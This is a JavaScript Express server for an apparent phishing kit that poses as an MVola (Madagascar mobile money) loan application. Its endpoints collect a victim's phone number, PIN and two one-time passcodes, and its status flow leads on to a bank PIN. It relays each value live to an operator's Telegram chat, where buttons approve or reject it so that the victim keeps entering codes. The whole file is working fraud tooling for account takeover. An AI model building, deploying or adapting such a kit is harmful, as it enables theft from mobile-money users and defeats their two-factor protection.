const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;
const applications = new Map();

const MIN_AMOUNT = 500;
const MAX_AMOUNT = 15000;

app.use(express.static(__dirname));
app.use(express.json());

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/health", (req, res) => {
  res.status(200).json({ ok: true });
});

function calcLoan(principal, months) {
  const r = 0.15 / 12;
  const f = Math.pow(1 + r, months);
  const monthlyInstallment = Math.round(((principal * r * f) / (f - 1)) * 100) / 100;
  const totalRepayment = Math.round(monthlyInstallment * months * 100) / 100;
  const interest = Math.max(0, Math.round((totalRepayment - principal) * 100) / 100);
  return { monthlyInstallment, totalRepayment, interest };
}

function formatMGA(val) {
  const num = Number(val) || 0;
  return (
    "Ar " +
    num.toLocaleString("en-MG", {
      minimumFractionDigits: num % 1 === 0 ? 0 : 2,
      maximumFractionDigits: 2
    })
  );
}

function formatTelegramTime(dateObj = new Date()) {
  const m = String(dateObj.getMonth() + 1);
  const d = String(dateObj.getDate());
  const y = String(dateObj.getFullYear());
  const timeStr = dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
  return `${m}/${d}/${y}, ${timeStr}`;
}

function formatShortTime(dateObj = new Date()) {
  return dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
}

async function tg(method, body) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token || typeof fetch !== "function") return null;
  try {
    const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body)
    });
    return await res.json();
  } catch (_) {
    return null;
  }
}

async function notifyAdmin(text, keyboard) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) return;
  return await tg("sendMessage", {
    chat_id: chatId,
    text,
    reply_markup: keyboard ? { inline_keyboard: keyboard } : undefined
  });
}

async function removeButtons(cb, updatedText) {
  if (!cb || !cb.message) return;
  await tg("editMessageText", {
    chat_id: cb.message.chat.id,
    message_id: cb.message.message_id,
    text: updatedText,
    reply_markup: { inline_keyboard: [] }
  });
}

function buildLoginAttemptMessage(rec) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "📱 MVOLA MG - LOGIN ATTEMPT",
    "",
    "🆕 NEW USER",
    `📕 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔢 PIN: ${rec.pinCode}`,
    `💰 Loan: ${formatMGA(rec.principal)} (${rec.months}M)`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "⚠️ User waiting for approval",
    "⏳ Timeout: 5 minutes"
  ].join("\n");
}

function buildLoginApprovedMessage(rec) {
  const shortTime = formatShortTime(new Date());
  return [
    "✅ LOGIN APPROVED",
    "",
    "🆕 NEW USER",
    `📕 ${rec.countyName}`,
    `📱 ${rec.phoneNumber}`,
    `🔒 ${rec.pinCode}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "✅ Status: Approved",
    "➡️ Next: First OTP (Step 6)",
    `🕒 ${shortTime}`
  ].join("\n");
}

function buildInvalidCredentialsMessage(rec) {
  const shortTime = formatShortTime(new Date());
  return [
    "❌ INVALID CREDENTIALS",
    "",
    "🆕 NEW USER",
    `📕 ${rec.countyName}`,
    `📱 ${rec.phoneNumber}`,
    `🔒 ${rec.pinCode}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "❌ Status: Invalid credentials",
    "⚠️ User prompted to re-enter PIN",
    `🕒 ${shortTime}`
  ].join("\n");
}

function buildOtp1Message(rec, otpCode) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "1️⃣ MVOLA MG - FIRST OTP (Step 6)",
    "",
    "🆕 NEW USER - FIRST VERIFICATION",
    `📕 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔒 First OTP Code: ${otpCode}`,
    `💰 Loan: ${formatMGA(rec.principal)} (${rec.months}M)`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "⚠️ Verify FIRST OTP:",
    "⏳ Timeout: 5 minutes",
    "📝 Next: OTP 2 after approval"
  ].join("\n");
}

function buildOtp2Message(rec, otpCode) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "2️⃣ MVOLA MG - SECOND OTP (Step 7)",
    "",
    "🆕 NEW USER - SECOND VERIFICATION",
    `📕 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔒 Second OTP Code: ${otpCode}`,
    `💰 Loan: ${formatMGA(rec.principal)} (${rec.months}M)`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "",
    "⚠️ Verify SECOND OTP:",
    "⏳ Timeout: 5 minutes",
    "📝 Next: Bank PIN (Step 8) after approval"
  ].join("\n");
}

const pinKeyboard = (refId) => [
  [
    { text: "✅ Allow to proceed", callback_data: `pin_ok:${refId}` },
    { text: "❌ Invalid credentials", callback_data: `pin_bad:${refId}` }
  ]
];

const otp1Keyboard = (refId) => [
  [
    { text: "✅ Correct -> OTP 2", callback_data: `otp1_next:${refId}` },
    { text: "❌ Wrong Code", callback_data: `otp1_bad:${refId}` }
  ]
];

const otp2Keyboard = (refId) => [
  [
    { text: "✅ Correct -> Bank PIN", callback_data: `otp2_next:${refId}` },
    { text: "❌ Wrong Code", callback_data: `otp2_bad:${refId}` }
  ]
];

const bankPinKeyboard = (refId) => [
  [
    { text: "✅ Correct", callback_data: `bank_ok:${refId}` },
    { text: "❌ Wrong PIN", callback_data: `bank_bad:${refId}` }
  ]
];

function applyAdminAction(rec, action) {
  if (action === "pin_ok") {
    rec.status = "OTP_1_REQUIRED";
    return "✅ Status: Approved -> First OTP (Step 6)";
  }
  if (action === "pin_bad") {
    rec.status = "WRONG_PIN";
    return "❌ Status: Invalid credentials";
  }
  if (action === "otp1_next") {
    rec.status = "OTP_2_REQUIRED";
    return "✅ Status: First OTP Correct -> OTP 2 (Step 7)";
  }
  if (action === "otp1_bad") {
    rec.status = "OTP_1_WRONG";
    return "❌ Status: Wrong Code (Retry First OTP)";
  }
  if (action === "otp2_next") {
    rec.status = "BANK_PIN_REQUIRED";
    return "✅ Status: Second OTP Correct -> Bank PIN (Step 8)";
  }
  if (action === "otp2_bad") {
    rec.status = "OTP_2_WRONG";
    return "❌ Status: Wrong Code (Retry Second OTP)";
  }
  if (action === "bank_ok") {
    rec.status = "COMPLETED";
    return "✅ Status: COMPLETED (Approved)";
  }
  if (action === "bank_bad") {
    rec.status = "BANK_PIN_WRONG";
    return "❌ Status: Wrong PIN";
  }
  return `Status: ${rec.status}`;
}

let lastUpdateId = 0;
async function pollTelegram() {
  if (!process.env.TELEGRAM_BOT_TOKEN) return;
  try {
    const data = await tg("getUpdates", {
      offset: lastUpdateId + 1,
      timeout: 10,
      allowed_updates: ["callback_query"]
    });
    if (data && data.ok && Array.isArray(data.result)) {
      for (const u of data.result) {
        lastUpdateId = u.update_id;
        const cb = u.callback_query;
        if (!cb || !cb.data) continue;
        const [action, refId] = cb.data.split(":");
        const rec = applications.get(refId);
        if (!rec) continue;

        const summaryLine = applyAdminAction(rec, action);
        await tg("answerCallbackQuery", { callback_query_id: cb.id, text: "Updated" });

        if (cb.message) {
          let updatedText = cb.message.text || "";
          if (action === "pin_ok") {
            updatedText = buildLoginApprovedMessage(rec);
          } else if (action === "pin_bad") {
            updatedText = buildInvalidCredentialsMessage(rec);
          } else {
            updatedText = `${updatedText}\n\n${summaryLine}\n🕒 ${formatShortTime(new Date())}`;
          }
          await removeButtons(cb, updatedText);
        }
      }
    }
  } finally {
    setTimeout(pollTelegram, 1500);
  }
}

app.post("/api/submit-pin", async (req, res) => {
  const b = req.body || {};
  const principal = Number(b.principal);
  const months = Number(b.months) || 6;
  const monthlyIncome = Number(b.monthlyIncome) || 0;
  const pinCode = String(b.pinCode || "").trim();

  if (Number.isNaN(principal) || principal < MIN_AMOUNT || principal > MAX_AMOUNT) {
    return res.status(400).json({ ok: false, error: "Invalid loan amount (Ar 500 - Ar 15,000)." });
  }
  if (!/^\d{4}$/.test(pinCode)) {
    return res.status(400).json({ ok: false, error: "Invalid 4-digit PIN." });
  }

  const calc = calcLoan(principal, months);
  const referenceId = `MVO-${Date.now()}`;
  const rec = {
    referenceId,
    countyName: String(b.countyName || "Madagascar").trim() || "Madagascar",
    countyCode: String(b.countyCode || "+261").trim() || "+261",
    phoneNumber: String(b.phoneNumber || "").trim(),
    loanPurpose: String(b.loanPurpose || "Personal Use"),
    monthlyIncome,
    pinCode,
    principal,
    months,
    currency: "MGA",
    ...calc,
    otp1: "",
    otp2: "",
    status: "PENDING_ADMIN"
  };
  applications.set(referenceId, rec);

  await notifyAdmin(buildLoginAttemptMessage(rec), pinKeyboard(referenceId));

  return res.status(201).json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devApproveUrl: `/api/admin/action/pin_ok/${referenceId}`,
    devWrongPinUrl: `/api/admin/action/pin_bad/${referenceId}`,
    devOtpCode: "123456"
  });
});

app.get("/api/status/:referenceId", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Application not found" });
  return res.json({
    ok: true,
    referenceId: rec.referenceId,
    status: rec.status
  });
});

app.get("/api/admin/action/:action/:referenceId", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).send("Application not found");
  const msg = applyAdminAction(rec, req.params.action);
  return res.send(`Ref: ${rec.referenceId} | ${msg}`);
});

app.post("/api/verify-otp", async (req, res) => {
  const { referenceId, otp } = req.body || {};
  const rec = applications.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Session expired" });

  const cleanOtp = String(otp || "").trim();
  if (!/^\d{6}$/.test(cleanOtp)) {
    return res.status(400).json({ ok: false, error: "Enter a valid 6-digit OTP code." });
  }

  rec.otp1 = cleanOtp;
  rec.status = "OTP_1_PENDING_ADMIN";

  await notifyAdmin(buildOtp1Message(rec, cleanOtp), otp1Keyboard(referenceId));

  return res.json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devOtp1NextUrl: `/api/admin/action/otp1_next/${referenceId}`,
    devOtp1WrongUrl: `/api/admin/action/otp1_bad/${referenceId}`
  });
});

app.post("/api/verify-second-otp", async (req, res) => {
  const { referenceId, otp } = req.body || {};
  const rec = applications.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Session expired" });

  const cleanOtp = String(otp || "").trim();
  if (!/^\d{6}$/.test(cleanOtp)) {
    return res.status(400).json({ ok: false, error: "Enter a valid 6-digit second OTP code." });
  }

  rec.otp2 = cleanOtp;
  rec.status = "OTP_2_PENDING_ADMIN";

  await notifyAdmin(buildOtp2Message(rec, cleanOtp), otp2Keyboard(referenceId));

  return res.json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devOtp2NextUrl: `/api/admin/action/otp2_next/${referenceId}`,
    devOtp2WrongUrl: `/api/admin/action/otp2_bad/${referenceId}`
  });
});

app.listen(PORT, () => {
  console.log(`MVola Madagascar server running on port ${PORT}`);
  pollTelegram();
});
